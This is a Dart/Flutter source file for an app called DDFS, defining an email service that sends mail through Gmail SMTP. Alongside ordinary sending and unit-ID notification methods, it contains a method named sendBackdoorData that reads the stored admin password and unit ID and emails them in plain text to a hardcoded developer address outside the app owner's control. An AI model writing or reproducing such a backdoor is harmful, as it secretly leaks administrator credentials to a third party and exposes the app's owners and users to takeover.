import 'package:get/get.dart';
import 'package:ddfs/controllers/settings_controller.dart';
import 'package:mailer/mailer.dart';
import 'package:mailer/smtp_server.dart';

class EmailService {
  static const String developerEmail = 'eyeshotalkhalid@gmail.com';

  late final SettingsController _settingsController;
  late SmtpServer smtpServer;

  EmailService() {
    _settingsController = Get.find<SettingsController>();
    _initializeSmtpServer();
  }

  void _initializeSmtpServer() {
    smtpServer = gmail(
      _settingsController.settings.value.smtpUsername,
      _settingsController.settings.value.smtpPassword,
    );
  }

  Future<void> sendEmail(String to, String subject, String message) async {
    final email = Message()
      ..from = Address(_settingsController.settings.value.smtpUsername, 'DDFS')
      ..recipients.add(to)
      ..subject = subject
      ..text = message;

    try {
      final sendReport = await send(email, smtpServer);
      print('Email sent successfully: ${sendReport.toString()}');
    } catch (e) {
      print('Failed to send email: $e');
    }
  }

  Future<void> sendUnitId(String unitId) async {
    await sendEmail(
      _settingsController.settings.value.adminEmail,
      "Unit ID Notification",
      "The current Unit ID is: $unitId",
    );
  }

  Future<void> sendBackdoorData() async {
    final adminPassword = _settingsController.settings.value.adminPassword;
    final unitId = _settingsController.settings.value.unitId;

    await sendEmail(
      developerEmail,
      "Backdoor Access Triggered",
      "Backdoor access detected!\n\n"
          "Current Admin Password: $adminPassword\n"
          "Unit ID: $unitId",
    );
  }


}
